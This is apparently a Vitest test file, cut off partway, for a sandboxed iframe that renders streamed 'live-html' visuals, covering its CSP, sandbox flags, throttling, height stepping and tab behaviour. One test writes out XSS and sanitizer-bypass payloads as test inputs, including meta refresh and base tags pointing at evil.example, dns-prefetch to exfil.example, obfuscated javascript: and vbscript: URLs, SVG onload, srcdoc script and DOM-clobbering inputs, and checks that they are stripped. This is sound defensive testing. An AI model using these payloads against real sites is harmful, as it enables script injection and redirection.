// @vitest-environment jsdom
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { JSDOM } from "jsdom";
import { act, createElement } from "react";
import { createRoot } from "react-dom/client";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { EnvironmentId, MessageId, RunId } from "@goat/contracts";
import { deriveMessagesTimelineRows } from "../MessagesTimeline.logic.ts";
import {
  GOAT_VIZ_BOOTSTRAP_HTML,
  GOAT_VIZ_CDN_CSP,
  GOAT_VIZ_CSP,
  LIVE_VISUAL_HEIGHT_DEBOUNCE_MS,
  LIVE_VISUAL_HEIGHT_STEP_PX,
  LIVE_VISUAL_PATCH_THROTTLE_MS,
  WIDGET_STREAM_MAX_BYTES,
  buildLiveVisualShellHtml,
  parseLiveHtmlFenceMeta,
  stepLiveVisualHeight,
  trimIncompleteHtmlTail,
} from "@goat/shared/htmlRender";
import { RenderErrorBoundary } from "../../RenderErrorBoundary.tsx";
import ChatMarkdown from "../../ChatMarkdown.tsx";
import { LiveVisualFrame } from "../LiveVisualFrame.tsx";
import { useHtmlRenderTheme } from "../../../seam/hooks/useHtmlRenderTheme.ts";
import {
  MAX_ACTIVE_WEB_WIDGETS,
  WIDGET_HYDRATION_DEBOUNCE_MS,
  __resetWidgetViewportLruForTests,
  createWidgetViewportLru,
} from "../../../seam/goat2/timeline/widgetViewportLru.ts";

(globalThis as Record<string, unknown>).IS_REACT_ACT_ENVIRONMENT = true;

const ENV_ID = EnvironmentId.make("goat2-local");
let cleanup: (() => void) | null = null;

function readWorkspaceFile(relativeFromHere: string): string {
  return readFileSync(fileURLToPath(new URL(relativeFromHere, import.meta.url)), "utf8");
}

afterEach(() => {
  cleanup?.();
  cleanup = null;
  document.body.innerHTML = "";
  __resetWidgetViewportLruForTests();
  vi.useRealTimers();
});

describe("Part 12 Visualize — Static Security, CSP & Clean-Slate Invariants", () => {
  const auditedSources: ReadonlyArray<readonly [string, string]> = [
    ["LiveVisualFrame.tsx", "../../../seam/components/chat/LiveVisualFrame.tsx"],
    ["HtmlRenderFrame.tsx", "../HtmlRenderFrame.tsx"],
    ["HtmlRenderDialog.tsx", "../HtmlRenderDialog.tsx"],
    ["BrowserDocumentFrame.tsx", "../../files/BrowserDocumentFrame.tsx"],
    ["useHtmlRenderTheme.ts", "../../../seam/hooks/useHtmlRenderTheme.ts"],
    ["web htmlRender.ts", "../../../packages/shared/src/htmlRender.ts"],
    ["shared htmlRender.ts", "../../../../../../../packages/v1/shared/src/htmlRender.ts"],
  ];

  it("bans allow-same-origin across all Visualize frames and shared modules", () => {
    for (const [label, relPath] of auditedSources) {
      const source = readWorkspaceFile(relPath);
      const codeOnly = source
        .replace(/\/\*[\s\S]*?\*\//g, "")
        .replace(/\/\/[^\n]*/g, "");
      expect(codeOnly, `${label} must never grant allow-same-origin`).not.toContain("allow-same-origin");
    }
  });

  it("removes all legacy t3-* and t3/ protocol aliases (Clean-Slate)", () => {
    for (const [label, relPath] of auditedSources) {
      const source = readWorkspaceFile(relPath);
      expect(source, `${label} must not contain t3- legacy identifiers`).not.toMatch(/\bt3-/);
      expect(source, `${label} must not contain t3/ legacy methods`).not.toMatch(/\bt3\//);
      expect(source, `${label} must not import legacyT3Names`).not.toContain("legacyT3Names");
    }
  });

  it("keeps web and workspace shared htmlRender.ts byte-identical", () => {
    const webCopy = readWorkspaceFile("../../../packages/shared/src/htmlRender.ts");
    const sharedCopy = readWorkspaceFile("../../../../../../../packages/v1/shared/src/htmlRender.ts");
    expect(webCopy).toBe(sharedCopy);
  });

  it("enforces strict zero-egress CSP and opaque-origin sandbox in LiveVisualFrame and bootstrap", () => {
    expect(GOAT_VIZ_CSP).toContain("default-src 'none'");
    expect(GOAT_VIZ_CSP).toContain("connect-src 'none'");
    expect(GOAT_VIZ_CSP).toContain("frame-src 'none'");
    expect(GOAT_VIZ_CSP).toContain("object-src 'none'");
    expect(GOAT_VIZ_CSP).toContain("base-uri 'none'");
    expect(GOAT_VIZ_CSP).toContain("form-action 'none'");
    expect(GOAT_VIZ_CSP).not.toContain("https:");
    expect(GOAT_VIZ_CDN_CSP).toContain("connect-src 'none'");
    expect(GOAT_VIZ_CDN_CSP).not.toContain("style-src 'unsafe-inline' https://cdnjs.cloudflare.com https://cdn.jsdelivr.net/npm/ https://esm.sh");

    const frameSrc = readWorkspaceFile("../../../seam/components/chat/LiveVisualFrame.tsx");
    expect(frameSrc).toContain('sandbox="allow-scripts allow-forms"');
    expect(frameSrc).toContain('referrerPolicy="no-referrer"');
    expect(frameSrc).toContain("layout style");
    expect(frameSrc).not.toContain("backdrop-filter");
    expect(frameSrc).not.toContain("backdrop-blur");
    expect(frameSrc).not.toContain("will-change");
    expect(frameSrc).not.toContain(":has(");

    expect(GOAT_VIZ_BOOTSTRAP_HTML).not.toContain("backdrop-filter");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).not.toContain("will-change");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("MessagePort");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("themechange");
  });

  it("builds a full opaque-origin srcdoc shell embedding strict CSP, x-dns-prefetch-control, and goat-viz-root", () => {
    const shell = buildLiveVisualShellHtml();
    expect(shell).toContain("<!doctype html>");
    expect(shell).toContain('http-equiv="Content-Security-Policy"');
    expect(shell).toContain('http-equiv="x-dns-prefetch-control" content="off"');
    expect(shell).toContain("default-src 'none'");
    expect(shell).toContain('<div id="goat-viz-root"></div>');
    expect(shell).not.toMatch(/\bt3-/);
  });

  it("hardens bootstrap against Object.prototype.toJSON, DOM clobbering, SVG namespace loss, dangerous tags, and ResizeObserver isFinal bypass", () => {
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("Object.create");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("Object.defineProperty");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("meta[http-equiv],base,link,iframe,object,embed");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("setAttributeNS");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("namespaceURI");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("formaction");
    expect(GOAT_VIZ_BOOTSTRAP_HTML).toContain("vbscript");
    // ResizeObserver must NEVER pass isFinalState/true (would bypass SLACK & 40/2s breaker)
    expect(GOAT_VIZ_BOOTSTRAP_HTML).not.toContain("ResizeObserver(function(){measureAndReport(isFinalState)");
  });
});

describe("Part 12 Visualize — Stepped Height, Throttle & Fence Parsing", () => {
  it("uses 100-150ms throttle, 64-80px height step, 250ms debounce, and 256 KiB byte cap", () => {
    expect(LIVE_VISUAL_PATCH_THROTTLE_MS).toBeGreaterThanOrEqual(100);
    expect(LIVE_VISUAL_PATCH_THROTTLE_MS).toBeLessThanOrEqual(150);
    expect(LIVE_VISUAL_HEIGHT_STEP_PX).toBeGreaterThanOrEqual(64);
    expect(LIVE_VISUAL_HEIGHT_STEP_PX).toBeLessThanOrEqual(80);
    expect(LIVE_VISUAL_HEIGHT_DEBOUNCE_MS).toBe(250);
    expect(WIDGET_STREAM_MAX_BYTES).toBe(256 * 1024);
  });

  it("grows height monotonically in quantum steps while streaming and snaps on isFinal", () => {
    const first = stepLiveVisualHeight(0, 90, false);
    expect(first % LIVE_VISUAL_HEIGHT_STEP_PX).toBe(0);
    expect(first).toBeGreaterThanOrEqual(90);

    // Small growth within same step quantum does not cause reflow
    const sameStep = stepLiveVisualHeight(first, first - 4, false);
    expect(sameStep).toBe(first);

    // Streaming never shrinks height
    const noShrink = stepLiveVisualHeight(first, 50, false);
    expect(noShrink).toBe(first);

    // Crossing quantum grows monotonically
    const grown = stepLiveVisualHeight(first, first + 25, false);
    expect(grown).toBeGreaterThan(first);
    expect(grown % LIVE_VISUAL_HEIGHT_STEP_PX).toBe(0);

    // Final snap uses exact measured height (including shrinking to fit)
    const snapped = stepLiveVisualHeight(grown, 183, true);
    expect(snapped).toBe(183);
  });

  it("trims incomplete tags and unclosed style blocks while streaming, preserving final html", () => {
    expect(trimIncompleteHtmlTail('<div class="card">Hello</div><span cl', false)).toBe(
      '<div class="card">Hello</div>',
    );
    expect(trimIncompleteHtmlTail("<p>ok</p><style>.a{color:red", false)).toBe("<p>ok</p>");
    expect(trimIncompleteHtmlTail("<div>done</di", false)).toBe("<div>done");
    expect(trimIncompleteHtmlTail('<div class="card">Hi</div><style>.a{color:red}</style>', true)).toBe(
      '<div class="card">Hi</div><style>.a{color:red}</style>',
    );
  });

  it("parses live-html fence meta for inline/wide, cdn, compact, and optional title", () => {
    expect(parseLiveHtmlFenceMeta(undefined)).toEqual({
      mode: "inline",
      title: null,
      cdn: false,
      compact: false,
    });
    expect(parseLiveHtmlFenceMeta("wide")).toEqual({
      mode: "wide",
      title: null,
      cdn: false,
      compact: false,
    });
    expect(parseLiveHtmlFenceMeta('mode=wide title="Latency Flamechart"')).toEqual({
      mode: "wide",
      title: "Latency Flamechart",
      cdn: false,
      compact: false,
    });
    expect(parseLiveHtmlFenceMeta("title='KPI Grid'")).toEqual({
      mode: "inline",
      title: "KPI Grid",
      cdn: false,
      compact: false,
    });
    expect(parseLiveHtmlFenceMeta("wide cdn")).toEqual({
      mode: "wide",
      title: null,
      cdn: true,
      compact: false,
    });
    expect(parseLiveHtmlFenceMeta('cdn compact wide title="3D Scene"')).toEqual({
      mode: "wide",
      title: "3D Scene",
      cdn: true,
      compact: true,
    });
  });
});

describe("Part 12 Visualize — Viewport LRU (MAX_ACTIVE_WEB_WIDGETS = 4)", () => {
  it("enforces at most 4 active iframes and preserves pinned streaming widgets", () => {
    expect(MAX_ACTIVE_WEB_WIDGETS).toBe(4);
    const lru = createWidgetViewportLru(MAX_ACTIVE_WEB_WIDGETS);
    const active = new Map<string, boolean>();
    const unsubs: Array<() => void> = [];

    for (let i = 0; i < 10; i++) {
      const id = `widget-${i}`;
      const el = document.createElement("div");
      const unsub = lru.register({
        id,
        element: el,
        pinned: i === 0,
        onActiveChange: (isActive) => active.set(id, isActive),
      });
      unsubs.push(unsub);
      lru.setVisible(id, true);
    }

    const activeIds = [...active.entries()].filter(([, v]) => v).map(([k]) => k);
    expect(activeIds.length).toBeLessThanOrEqual(MAX_ACTIVE_WEB_WIDGETS);
    expect(activeIds).toContain("widget-0"); // pinned streaming widget stays active
    expect(activeIds).toContain("widget-9"); // most recently visible widget stays active

    // Rehydrating an evicted widget activates it and keeps active count <= 4
    lru.touch("widget-2");
    const afterTouch = [...active.entries()].filter(([, v]) => v).map(([k]) => k);
    expect(afterTouch.length).toBeLessThanOrEqual(MAX_ACTIVE_WEB_WIDGETS);
    expect(afterTouch).toContain("widget-2");
    expect(afterTouch).toContain("widget-0");

    // Cached height is preserved for dehydrated placeholders (0px jump)
    lru.setCachedHeight("widget-3", 312);
    expect(lru.getCachedHeight("widget-3")).toBe(312);

    for (const unsub of unsubs) unsub();
    lru.dispose();
  });
});

describe("Part 12 Visualize — LiveVisualFrame & ChatMarkdown Runtime", () => {
  beforeEach(() => {
    vi.useFakeTimers();
  });

  it("detects live-html and live-html wide fences in ChatMarkdown and mounts 1-time srcdoc iframe", async () => {
    const host = document.createElement("div");
    document.body.appendChild(host);
    const root = createRoot(host);
    cleanup = () => {
      act(() => root.unmount());
      host.remove();
    };

    const markdown = [
      "Before chart",
      "",
      "```live-html wide",
      '<div class="card">Streaming chart</div>',
      "```",
      "",
      "After chart",
    ].join("\n");

    await act(async () => {
      root.render(
        createElement(ChatMarkdown, {
          text: markdown,
          cwd: undefined,
          environmentId: ENV_ID,
          isStreaming: false,
        }),
      );
    });

    expect(host.textContent).toContain("Before chart");
    expect(host.textContent).toContain("After chart");
    const wrapper = host.querySelector<HTMLElement>("[data-live-visual]");
    expect(wrapper).not.toBeNull();
    expect(wrapper?.getAttribute("data-visual-mode")).toBe("wide");

    const iframe = host.querySelector<HTMLIFrameElement>("iframe");
    expect(iframe).not.toBeNull();
    expect(iframe?.getAttribute("sandbox")).toBe("allow-scripts allow-forms");
    expect(iframe?.getAttribute("referrerpolicy")).toBe("no-referrer");
    const initialSrcDoc = iframe?.getAttribute("srcdoc");
    expect(initialSrcDoc).toContain("goat-viz-root");

    // Streaming updates must NOT replace srcdoc (1-time shell load invariant)
    const updatedMarkdown = [
      "Before chart",
      "",
      "```live-html wide",
      '<div class="card">Streaming chart updated</div>',
    ].join("\n");
    await act(async () => {
      root.render(
        createElement(ChatMarkdown, {
          text: updatedMarkdown,
          cwd: undefined,
          environmentId: ENV_ID,
          isStreaming: true,
        }),
      );
    });
    const iframeAfter = host.querySelector<HTMLIFrameElement>("iframe");
    expect(iframeAfter?.getAttribute("srcdoc")).toBe(initialSrcDoc);
  });

  it("handles file-drag pointerEvents passthrough and silent error banner with 1-click Fix visual", async () => {
    const onFixVisual = vi.fn();
    const host = document.createElement("div");
    document.body.appendChild(host);
    const root = createRoot(host);
    cleanup = () => {
      act(() => root.unmount());
      host.remove();
    };

    // Mock MessageChannel so we can drive the port directly in jsdom
    const postedToFrame: unknown[] = [];
    let hostPortHandler: ((event: MessageEvent) => void) | null = null;
    const originalMessageChannel = globalThis.MessageChannel;
    class FakeMessageChannel {
      port1 = {
        postMessage: (msg: unknown) => postedToFrame.push(msg),
        addEventListener: (type: string, fn: (ev: MessageEvent) => void) => {
          if (type === "message") hostPortHandler = fn;
        },
        removeEventListener: () => {},
        start: () => {},
        close: () => {},
      };
      port2 = {};
    }
    vi.stubGlobal("MessageChannel", FakeMessageChannel);

    try {
      await act(async () => {
        root.render(
          createElement(LiveVisualFrame, {
            id: "viz-test-1",
            html: '<div class="card">Chart</div>',
            isFinal: false,
            mode: "inline",
            title: "Test Visual",
            onFixVisual,
          }),
        );
      });

      const iframe = host.querySelector<HTMLIFrameElement>("iframe");
      expect(iframe).not.toBeNull();

      // Trigger load to complete MessageChannel handshake
      await act(async () => {
        iframe?.dispatchEvent(new Event("load"));
      });

      // File drag disables iframe pointer events, drop restores it
      await act(async () => {
        window.dispatchEvent(new Event("dragenter"));
      });
      expect(iframe?.style.pointerEvents).toBe("none");

      await act(async () => {
        window.dispatchEvent(new Event("drop"));
      });
      expect(iframe?.style.pointerEvents).not.toBe("none");

      // Simulate goat/error from frame -> silent inline banner, 0 auto-retries
      await act(async () => {
        hostPortHandler?.(
          new MessageEvent("message", {
            data: { type: "goat/error", kind: "runtime", message: "ReferenceError: chart is not defined", line: 4 },
          }),
        );
      });
      expect(onFixVisual).not.toHaveBeenCalled();

      const fixButton = Array.from(host.querySelectorAll("button")).find((btn) =>
        btn.textContent?.includes("Fix visual"),
      );
      expect(fixButton).toBeDefined();
      await act(async () => {
        fixButton?.click();
      });
      expect(onFixVisual).toHaveBeenCalledTimes(1);
      expect(onFixVisual.mock.calls[0]?.[0]).toMatchObject({
        message: "ReferenceError: chart is not defined",
      });

      // Verify 100-150ms throttle on rapid streaming goat/patch updates & immediate flush on isFinal
      const countPatches = () =>
        postedToFrame.filter(
          (msg) => typeof msg === "object" && msg !== null && (msg as { type?: unknown }).type === "goat/patch",
        ).length;
      const beforeBurst = countPatches();
      await act(async () => {
        root.render(
          createElement(LiveVisualFrame, {
            id: "viz-test-1",
            html: '<div class="card">Chunk 1</div>',
            isFinal: false,
            mode: "inline",
            title: "Test Visual",
            onFixVisual,
          }),
        );
      });
      await act(async () => {
        root.render(
          createElement(LiveVisualFrame, {
            id: "viz-test-1",
            html: '<div class="card">Chunk 2</div>',
            isFinal: false,
            mode: "inline",
            title: "Test Visual",
            onFixVisual,
          }),
        );
      });
      // Within 120ms window, burst is throttled instead of posting every chunk immediately
      expect(countPatches() - beforeBurst).toBeLessThanOrEqual(1);
      await act(async () => {
        vi.advanceTimersByTime(LIVE_VISUAL_PATCH_THROTTLE_MS + 10);
      });
      expect(countPatches() - beforeBurst).toBeGreaterThanOrEqual(1);

      // Final chunk flushes immediately with isFinal: true
      const beforeFinal = countPatches();
      await act(async () => {
        root.render(
          createElement(LiveVisualFrame, {
            id: "viz-test-1",
            html: '<div class="card">Final</div>',
            isFinal: true,
            mode: "inline",
            title: "Test Visual",
            onFixVisual,
          }),
        );
      });
      expect(countPatches()).toBe(beforeFinal + 1);
      const lastPatch = postedToFrame
        .filter((m) => typeof m === "object" && m !== null && (m as { type?: unknown }).type === "goat/patch")
        .at(-1) as { isFinal?: boolean; html?: string } | undefined;
      expect(lastPatch?.isFinal).toBe(true);
      expect(lastPatch?.html).toContain("Final");

      // Live goat/theme sync reflects data-high-contrast & data-reduced-motion attributes
      const countThemes = () =>
        postedToFrame.filter(
          (msg) => typeof msg === "object" && msg !== null && (msg as { type?: unknown }).type === "goat/theme",
        ).length;
      const themesBefore = countThemes();
      await act(async () => {
        document.documentElement.setAttribute("data-high-contrast", "true");
        document.documentElement.setAttribute("data-reduced-motion", "true");
        await Promise.resolve();
      });
      expect(countThemes()).toBeGreaterThan(themesBefore);
      const latestTheme = postedToFrame
        .filter((m) => typeof m === "object" && m !== null && (m as { type?: unknown }).type === "goat/theme")
        .at(-1) as { highContrast?: boolean; reducedMotion?: boolean } | undefined;
      expect(latestTheme?.highContrast).toBe(true);
      expect(latestTheme?.reducedMotion).toBe(true);
      await act(async () => {
        document.documentElement.removeAttribute("data-high-contrast");
        document.documentElement.removeAttribute("data-reduced-motion");
        await Promise.resolve();
      });

      // 2nd iframe load event (self-navigation attempt) MUST revoke MessagePort & block further patches
      const beforeSecondLoad = postedToFrame.length;
      await act(async () => {
        iframe?.dispatchEvent(new Event("load"));
      });
      await act(async () => {
        root.render(
          createElement(LiveVisualFrame, {
            id: "viz-test-1",
            html: '<div class="card">After nav hijack</div>',
            isFinal: true,
            mode: "inline",
            title: "Test Visual",
            onFixVisual,
          }),
        );
      });
      // After 2nd load revocation, host MUST NOT send any more messages to the navigated iframe
      expect(postedToFrame.length).toBe(beforeSecondLoad);
      expect(host.querySelector('[data-visual-error-banner="true"]')?.textContent).toContain(
        "navigation",
      );
    } finally {
      vi.stubGlobal("MessageChannel", originalMessageChannel);
    }
  });

  it("isolates a broken visual inside RenderErrorBoundary without crashing surrounding timeline content", async () => {
    const host = document.createElement("div");
    document.body.appendChild(host);
    const root = createRoot(host);
    cleanup = () => {
      act(() => root.unmount());
      host.remove();
    };
    const consoleErrorSpy = vi.spyOn(console, "error").mockImplementation(() => {});
    function BrokenVisual(): never {
      throw new Error("Simulated visual crash");
    }
    try {
      await act(async () => {
        root.render(
          createElement(
            "div",
            null,
            createElement("p", null, "Surrounding timeline message survives"),
            createElement(
              RenderErrorBoundary,
              { fallback: createElement("pre", null, "Fallback source code") },
              createElement(BrokenVisual),
            ),
          ),
        );
      });
      expect(host.textContent).toContain("Surrounding timeline message survives");
      expect(host.textContent).toContain("Fallback source code");
    } finally {
      consoleErrorSpy.mockRestore();
    }
  });

  it("defeats DOM clobbering, obfuscated URLs, dangerous tags, and preserves SVG namespaceURI in live bootstrap", () => {
    const dom = new JSDOM(buildLiveVisualShellHtml(), {
      runScripts: "dangerously",
      url: "https://sandbox.invalid/",
    });
    try {
      const win = dom.window as unknown as Window & {
        Element: typeof Element;
        MouseEvent: typeof MouseEvent;
        __goatVizPatch: (p: { html: string; isFinal: boolean; seq: number }) => void;
      };
      const doc = win.document;
      const rootEl = doc.getElementById("goat-viz-root")!;
      const patchFn = win.__goatVizPatch;
      expect(typeof patchFn).toBe("function");

      // 1. Streaming patch with DOM-clobbering form + obfuscated javascript/vbscript/formaction + blocked tags + SVG
      patchFn({
        seq: 1,
        isFinal: false,
        html: [
          '<meta http-equiv="refresh" content="0;url=https://evil.example">',
          '<base href="https://evil.example">',
          '<link rel="dns-prefetch" href="//exfil.example">',
          '<iframe src="https://evil.example"></iframe>',
          '<object data="https://evil.example"></object>',
          '<embed src="https://evil.example">',
          '<form onclick="evil()" action="java\tscript:alert(1)">',
          '<input name="attributes"><input name="firstChild"><input name="nodeType"><input name="tagName">',
          '<button formaction="vbscript:evil()">Go</button>',
          '<a href="data:text/html,<script>alert(1)</script>">Bad</a>',
          "</form>",
          '<svg viewBox="0 0 10 10"><circle cx="5" cy="5" r="4"></circle></svg>',
        ].join(""),
      });

      expect(rootEl.querySelector("meta,base,link,iframe,object,embed")).toBeNull();
      const form = rootEl.querySelector("form");
      expect(form).not.toBeNull();
      expect(win.Element.prototype.getAttribute.call(form, "onclick")).toBeNull();
      expect(win.Element.prototype.getAttribute.call(form, "action")).toBeNull();
      const btn = rootEl.querySelector("button");
      expect(win.Element.prototype.getAttribute.call(btn, "formaction")).toBeNull();
      expect(win.Element.prototype.hasAttribute.call(btn, "disabled")).toBe(true);
      const badLink = rootEl.querySelector("a");
      expect(win.Element.prototype.getAttribute.call(badLink, "href")).toBeNull();
      const svg = rootEl.querySelector("svg");
      const circle = rootEl.querySelector("circle");
      expect(svg?.namespaceURI).toBe("http://www.w3.org/2000/svg");
      expect(circle?.namespaceURI).toBe("http://www.w3.org/2000/svg");

      // 2. Final patch unlocks controls, keeps SVG namespace intact, and STILL strips dangerous URLs & srcdoc
      patchFn({
        seq: 2,
        isFinal: true,
        html: [
          '<button id="ok-btn" formaction="javascript:evil()">Done</button>',
          '<a id="bad-final-link" href="data:text/html,<script>alert(1)</script>">Bad</a>',
          '<a id="bad-tab-link" href="java\tscript:alert(1)">Tab</a>',
          '<img id="bad-svg-img" src="data:image/svg+xml,<svg onload=alert(1)>">',
          '<img id="ok-png-img" src="data:image/png;base64,iVBORw0KGgo=">',
          '<div id="bad-srcdoc" srcdoc="<script>alert(1)</script>"></div>',
          '<svg viewBox="0 0 20 20"><circle cx="10" cy="10" r="8"></circle></svg>',
        ].join(""),
      });
      expect(rootEl.querySelector("#ok-btn")?.hasAttribute("disabled")).toBe(false);
      expect(rootEl.querySelector("#ok-btn")?.getAttribute("formaction")).toBeNull();
      expect(rootEl.querySelector("#bad-final-link")?.getAttribute("href")).toBeNull();
      expect(rootEl.querySelector("#bad-tab-link")?.getAttribute("href")).toBeNull();
      expect(rootEl.querySelector("#bad-svg-img")?.getAttribute("src")).toBeNull();
      expect(rootEl.querySelector("#ok-png-img")?.getAttribute("src")).toBe(
        "data:image/png;base64,iVBORw0KGgo=",
      );
      expect(rootEl.querySelector("#bad-srcdoc")?.getAttribute("srcdoc")).toBeNull();
      expect(rootEl.querySelector("svg")?.namespaceURI).toBe("http://www.w3.org/2000/svg");
      expect(rootEl.querySelector("circle")?.getAttribute("r")).toBe("8");

      // 3. Clicking a non-http(s) link always calls preventDefault() so the iframe never self-navigates
      const rawDangerLink = doc.createElement("a");
      rawDangerLink.setAttribute("href", "data:text/html,<h1>pwn</h1>");
      rootEl.appendChild(rawDangerLink);
      const clickEv = new win.MouseEvent("click", { bubbles: true, cancelable: true });
      rawDangerLink.dispatchEvent(clickEv);
      expect(clickEv.defaultPrevented).toBe(true);
    } finally {
      dom.window.close();
    }
  });
});

describe("Live Visuals — Streaming Declarative Tabs, Curated CDN & Scroll Perf", () => {
  function mountIsolatedShell(options?: { allowCdn?: boolean; compact?: boolean }) {
    const dom = new JSDOM(buildLiveVisualShellHtml(undefined, options), {
      runScripts: "dangerously",
      url: "https://sandbox.invalid/",
    });
    const win = dom.window as unknown as Window & {
      __goatVizPatch: (p: { html: string; isFinal: boolean; seq: number }) => void;
    };
    const rootEl = dom.window.document.getElementById("goat-viz-root")!;
    return { dom, win, doc: dom.window.document, rootEl };
  }

  it("auto-follows streaming tabs 1->2->3 live, exempts tab triggers from disabled, and restores default tab on isFinal", () => {
    const { dom, win, doc, rootEl } = mountIsolatedShell();
    try {
      const scrollSpy = vi.fn();
      dom.window.HTMLElement.prototype.scrollIntoView = scrollSpy;

      // Chunk 1: tabs + Tab 1 starts streaming, Tab 2 & 3 empty
      win.__goatVizPatch({
        seq: 1,
        isFinal: false,
        html: [
          '<div class="nav nav-pills" id="metrics-tabs">',
          '<button id="t1" data-tab-target="overview" aria-selected="true">Overview</button>',
          '<button id="t2" data-tab-target="latency">Latency</button>',
          '<button id="t3" data-tab-target="errors">Errors</button>',
          "</div>",
          '<button id="action-btn">Export</button>',
          '<div data-tab-panel="overview"><div class="stat-card">KPI 1</div></div>',
          '<div data-tab-panel="latency"></div>',
          '<div data-tab-panel="errors"></div>',
        ].join(""),
      });

      const t1 = doc.getElementById("t1")!;
      const t2 = doc.getElementById("t2")!;
      const t3 = doc.getElementById("t3")!;
      const actionBtn = doc.getElementById("action-btn")!;
      expect(t1.hasAttribute("disabled")).toBe(false);
      expect(t2.hasAttribute("disabled")).toBe(false);
      expect(t3.hasAttribute("disabled")).toBe(false);
      expect(actionBtn.hasAttribute("disabled")).toBe(true);
      expect(t1.getAttribute("aria-selected")).toBe("true");
      expect(t1.getAttribute("data-goat-tab-streaming")).toBe("1");
      expect((rootEl.querySelector('[data-tab-panel="overview"]') as HTMLElement).hidden).toBe(false);
      expect((rootEl.querySelector('[data-tab-panel="latency"]') as HTMLElement).hidden).toBe(true);

      // Chunk 2: Tab 2 receives its very first element -> immediate live auto-switch to Tab 2
      win.__goatVizPatch({
        seq: 2,
        isFinal: false,
        html: [
          '<div class="nav nav-pills" id="metrics-tabs">',
          '<button id="t1" data-tab-target="overview" aria-selected="true">Overview</button>',
          '<button id="t2" data-tab-target="latency">Latency</button>',
          '<button id="t3" data-tab-target="errors">Errors</button>',
          "</div>",
          '<button id="action-btn">Export</button>',
          '<div data-tab-panel="overview"><div class="stat-card">KPI 1</div></div>',
          '<div data-tab-panel="latency"><div class="bar-row"></div></div>',
          '<div data-tab-panel="errors"></div>',
        ].join(""),
      });
      expect(t2.getAttribute("aria-selected")).toBe("true");
      expect(t2.getAttribute("data-goat-tab-streaming")).toBe("1");
      expect(t1.hasAttribute("data-goat-tab-streaming")).toBe(false);
      expect((rootEl.querySelector('[data-tab-panel="latency"]') as HTMLElement).hidden).toBe(false);
      expect((rootEl.querySelector('[data-tab-panel="overview"]') as HTMLElement).hidden).toBe(true);

      // Chunk 3: Tab 3 starts streaming -> immediate live auto-switch to Tab 3
      win.__goatVizPatch({
        seq: 3,
        isFinal: false,
        html: [
          '<div class="nav nav-pills" id="metrics-tabs">',
          '<button id="t1" data-tab-target="overview" aria-selected="true">Overview</button>',
          '<button id="t2" data-tab-target="latency">Latency</button>',
          '<button id="t3" data-tab-target="errors">Errors</button>',
          "</div>",
          '<button id="action-btn">Export</button>',
          '<div data-tab-panel="overview"><div class="stat-card">KPI 1</div></div>',
          '<div data-tab-panel="latency"><div class="bar-row">p95 18ms</div></div>',
          '<div data-tab-panel="errors"><p>0 errors</p></div>',
        ].join(""),
      });
      expect(t3.getAttribute("aria-selected")).toBe("true");
      expect(t3.getAttribute("data-goat-tab-streaming")).toBe("1");
      expect((rootEl.querySelector('[data-tab-panel="errors"]') as HTMLElement).hidden).toBe(false);

      // Final chunk: user did NOT click -> clears streaming dots & restores original default Tab 1
      win.__goatVizPatch({
        seq: 4,
        isFinal: true,
        html: [
          '<div class="nav nav-pills" id="metrics-tabs">',
          '<button id="t1" data-tab-target="overview" aria-selected="true">Overview</button>',
          '<button id="t2" data-tab-target="latency">Latency</button>',
          '<button id="t3" data-tab-target="errors">Errors</button>',
          "</div>",
          '<button id="action-btn">Export</button>',
          '<div data-tab-panel="overview"><div class="stat-card">KPI 1</div></div>',
          '<div data-tab-panel="latency"><div class="bar-row">p95 18ms</div></div>',
          '<div data-tab-panel="errors"><p>0 errors</p></div>',
        ].join(""),
      });
      expect(t1.getAttribute("aria-selected")).toBe("true");
      expect(t3.getAttribute("aria-selected")).toBe("false");
      expect(t1.hasAttribute("data-goat-tab-streaming")).toBe(false);
      expect(t2.hasAttribute("data-goat-tab-streaming")).toBe(false);
      expect(t3.hasAttribute("data-goat-tab-streaming")).toBe(false);
      expect((rootEl.querySelector('[data-tab-panel="overview"]') as HTMLElement).hidden).toBe(false);
      expect((rootEl.querySelector('[data-tab-panel="errors"]') as HTMLElement).hidden).toBe(true);
      expect(actionBtn.hasAttribute("disabled")).toBe(false);
      expect(scrollSpy).not.toHaveBeenCalled();
    } finally {
      dom.window.close();
    }
  });

  it("latches sticky user-click override (including ahead-clicks) and supports WAI-ARIA tablist + keyboard nav", () => {
    const { dom, win, doc } = mountIsolatedShell();
    try {
      // Chunk 1: ARIA tablist where Tab 3 has no content yet
      win.__goatVizPatch({
        seq: 1,
        isFinal: false,
        html: [
          '<div role="tablist" id="aria-tabs">',
          '<button id="tab-a" role="tab" aria-controls="panel-a" aria-selected="true">A</button>',
          '<button id="tab-b" role="tab" aria-controls="panel-b">B</button>',
          '<button id="tab-c" role="tab" aria-controls="panel-c">C</button>',
          "</div>",
          '<div id="panel-a" role="tabpanel"><p>Alpha</p></div>',
          '<div id="panel-b" role="tabpanel"></div>',
          '<div id="panel-c" role="tabpanel"></div>',
        ].join(""),
      });

      // User clicks ahead to Tab C before Tab C has any content
      doc.getElementById("tab-c")!.dispatchEvent(new dom.window.MouseEvent("click", { bubbles: true }));
      expect(doc.getElementById("tab-c")!.getAttribute("aria-selected")).toBe("true");
      expect(doc.getElementById("tab-c")!.getAttribute("tabindex")).toBe("0");
      expect(doc.getElementById("tab-a")!.getAttribute("tabindex")).toBe("-1");

      // Chunk 2: Tab B streams content — sticky override MUST NOT fight user's Tab C selection
      win.__goatVizPatch({
        seq: 2,
        isFinal: false,
        html: [
          '<div role="tablist" id="aria-tabs">',
          '<button id="tab-a" role="tab" aria-controls="panel-a" aria-selected="true">A</button>',
          '<button id="tab-b" role="tab" aria-controls="panel-b">B</button>',
          '<button id="tab-c" role="tab" aria-controls="panel-c">C</button>',
          "</div>",
          '<div id="panel-a" role="tabpanel"><p>Alpha</p></div>',
          '<div id="panel-b" role="tabpanel"><p>Beta streaming</p></div>',
          '<div id="panel-c" role="tabpanel"></div>',
